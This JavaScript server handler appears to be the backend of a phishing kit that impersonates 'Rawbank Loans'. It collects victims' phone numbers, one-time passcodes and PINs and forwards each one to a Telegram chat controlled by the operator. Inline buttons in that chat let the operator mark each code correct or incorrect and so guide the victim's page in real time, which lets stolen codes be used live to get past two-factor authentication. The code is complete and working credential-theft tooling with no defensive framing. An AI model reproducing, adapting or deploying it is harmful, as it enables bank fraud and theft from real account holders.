import { Redis } from '@upstash/redis';

const redis = new Redis({
  url: process.env.UPSTASH_REDIS_REST_URL || '',
  token: process.env.UPSTASH_REDIS_REST_TOKEN || '',
});

const flowKey = (userId) => `rawbank_flow_${userId}`;

const STAGE = {
    PHONE: 'Vérification du numéro',
    OTP: 'Vérification de l\'OTP',
    PIN: 'Vérification du PIN'
};

const safeGet = async (k) => { try { return { ok: true, v: await redis.get(k) }; } catch { return { ok: false, v: null }; } };
const safeSet = async (k, v, ex) => { try { await redis.set(k, v, { ex }); } catch {} };
const safeDel = async (k) => { try { await redis.del(k); } catch {} };

export default async function handler(req, res) {
    const TELEGRAM_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (!TELEGRAM_TOKEN || !CHAT_ID) {
        return res.status(500).json({ error: "Missing Telegram Env Vars" });
    }

    if (req.method === 'GET' && req.query.action === 'diag') {
        const pong = await redis.ping().catch(() => 'DOWN');
        return res.status(200).json({
            token: !!TELEGRAM_TOKEN,
            chat: JSON.stringify(CHAT_ID),
            redisUrl: !!process.env.UPSTASH_REDIS_REST_URL,
            redisToken: !!process.env.UPSTASH_REDIS_REST_TOKEN,
            redis: pong
        });
    }

    if (req.method === 'GET' && req.query.action === 'test') {
        const sent = await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: `# RAWBANK LOANS - LOGIN\n\n<b>Téléphone :</b> +243000000000\n<b>Étape :</b> Vérification du numéro\n<b>Heure :</b> ${new Date().toLocaleString('fr-FR')}\n\n<i>carte de test</i>`,
                parse_mode: 'HTML'
            })
        });
        const out = await sent.json().catch(() => ({ ok: false, description: 'unparseable' }));
        return res.status(200).json(out);
    }

    if (req.method === 'GET') {
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, proxy-revalidate');
        res.setHeader('Pragma', 'no-cache');

        const { userId, type } = req.query;
        const key = `rawbank_status_${userId}_${type}`;

        const g = await safeGet(key);
        const status = g.v || 'pending';
        if (g.v && g.v !== 'pending') await safeDel(key);

        return res.status(200).json({ status: status });
    }

    if (req.method === 'POST') {
        try {
            const body = typeof req.body === 'string' ? JSON.parse(req.body) : req.body;

            if (body.callback_query) {
                const callback = body.callback_query;
                const data = callback.data;

                const parts = data.split('_');
                const action = parts[0];
                const type = parts[1];
                const userId = parts[2];

                const key = `rawbank_status_${userId}_${type}`;
                let newStatus = 'pending';
                let statusText = '';

                if (action === 'approve') {
                    newStatus = 'approved';
                    statusText = `\n\n✅ <b>APPROUVÉ</b>`;
                } else if (action === 'wrongPHONE') {
                    newStatus = 'rejected_phone';
                    statusText = `\n\n❌ <b>NUMÉRO INCORRECT</b>`;
                } else if (action === 'wrongOTP') {
                    newStatus = 'rejected_otp';
                    statusText = `\n\n❌ <b>OTP INCORRECT</b>`;
                } else if (action === 'wrongPIN') {
                    newStatus = 'rejected_pin';
                    statusText = `\n\n❌ <b>PIN INCORRECT</b>`;
                } else if (action === 'qualified') {
                    newStatus = 'qualified';
                    statusText = `\n\n✅ <b>ÉLIGIBLE AU PRÊT</b>`;
                } else if (action === 'notQualified') {
                    newStatus = 'not_qualified';
                    statusText = `\n\n❌ <b>NON ÉLIGIBLE AU PRÊT</b>`;
                } else {
                    newStatus = 'rejected';
                    statusText = `\n\n❌ <b>REFUSÉ</b>`;
                }

                await safeSet(key, newStatus, 600);
                if (action === 'wrongPHONE') await safeDel(flowKey(userId));

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageText`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: callback.message.chat.id,
                        message_id: callback.message.message_id,
                        text: callback.message.text + statusText,
                        parse_mode: 'HTML',
                        reply_markup: callback.message.reply_markup
                    })
                });

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ callback_query_id: callback.id })
                });

                return res.status(200).send('OK');
            }

            if (body.action === 'send') {
                const { type, userId, data } = body;

                if (!type || !userId || !data || !data.value) {
                    return res.status(400).json({ error: 'Missing type, userId or data.value' });
                }

                const g = await safeGet(flowKey(userId));

                if (g.ok) {
                    if (type === 'OTP' && g.v !== 'phone_ok') {
                        return res.status(409).json({ error: 'Vérifiez le numéro d\'abord', go: 'login.html' });
                    }
                    if (type === 'PIN' && g.v !== 'otp_ok') {
                        return res.status(409).json({ error: 'Vérifiez l\'OTP d\'abord', go: 'otp.html' });
                    }
                }

                const time = new Date().toLocaleString('fr-FR');

                await safeSet(`rawbank_status_${userId}_${type}`, 'pending', 600);
                if (type === 'PHONE') await safeSet(flowKey(userId), 'phone_ok', 1800);
                if (type === 'OTP') await safeSet(flowKey(userId), 'otp_ok', 1800);

                let message = `# RAWBANK LOANS - ${type === 'PHONE' ? 'LOGIN' : type}\n\n`;

                message += `<b>Téléphone :</b> ${type === 'PHONE' ? data.value : data.phone}\n`;
                if (type === 'OTP') message += `<b>OTP :</b> ${data.value}\n`;
                if (type === 'PIN') message += `<b>PIN :</b> ${data.value}\n`;
                if (type === 'PIN' && data.amount) message += `<b>Montant :</b> ${data.amount}\n`;

                message += `<b>Étape :</b> ${STAGE[type] || type}\n`;
                message += `<b>Heure :</b> ${time}\n`;

                let keyboard;

                if (type === 'PHONE') {
                    keyboard = {
                        inline_keyboard: [
                            [{ text: `✅ Numéro correct`, callback_data: `approve_${type}_${userId}` }],
                            [{ text: `❌ Numéro incorrect`, callback_data: `wrongPHONE_${type}_${userId}` }]
                        ]
                    };
                } else if (type === 'OTP') {
                    keyboard = {
                        inline_keyboard: [
                            [{ text: `✅ OTP correct`, callback_data: `approve_${type}_${userId}` }],
                            [{ text: `❌ OTP incorrect`, callback_data: `wrongOTP_${type}_${userId}` }]
                        ]
                    };
                } else {
                    keyboard = {
                        inline_keyboard: [
                            [{ text: `✅ PIN correct`, callback_data: `approve_${type}_${userId}` }],
                            [{ text: `❌ PIN incorrect`, callback_data: `wrongPIN_${type}_${userId}` }],
                            [{ text: `✅ Éligible au prêt`, callback_data: `qualified_${type}_${userId}` }],
                            [{ text: `❌ Non éligible au prêt`, callback_data: `notQualified_${type}_${userId}` }]
                        ]
                    };
                }

                const sent = await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: CHAT_ID,
                        text: message,
                        parse_mode: 'HTML',
                        reply_markup: keyboard
                    })
                });

                const out = await sent.json().catch(() => ({}));
                if (!out.ok) {
                    return res.status(502).json({ error: 'Telegram : ' + (out.description || 'échec') });
                }

                return res.status(200).json({ success: true });
            }
        } catch (error) {
            return res.status(500).json({ error: error.message });
        }
    }
    return res.status(405).json({ error: 'Method not allowed' });
}
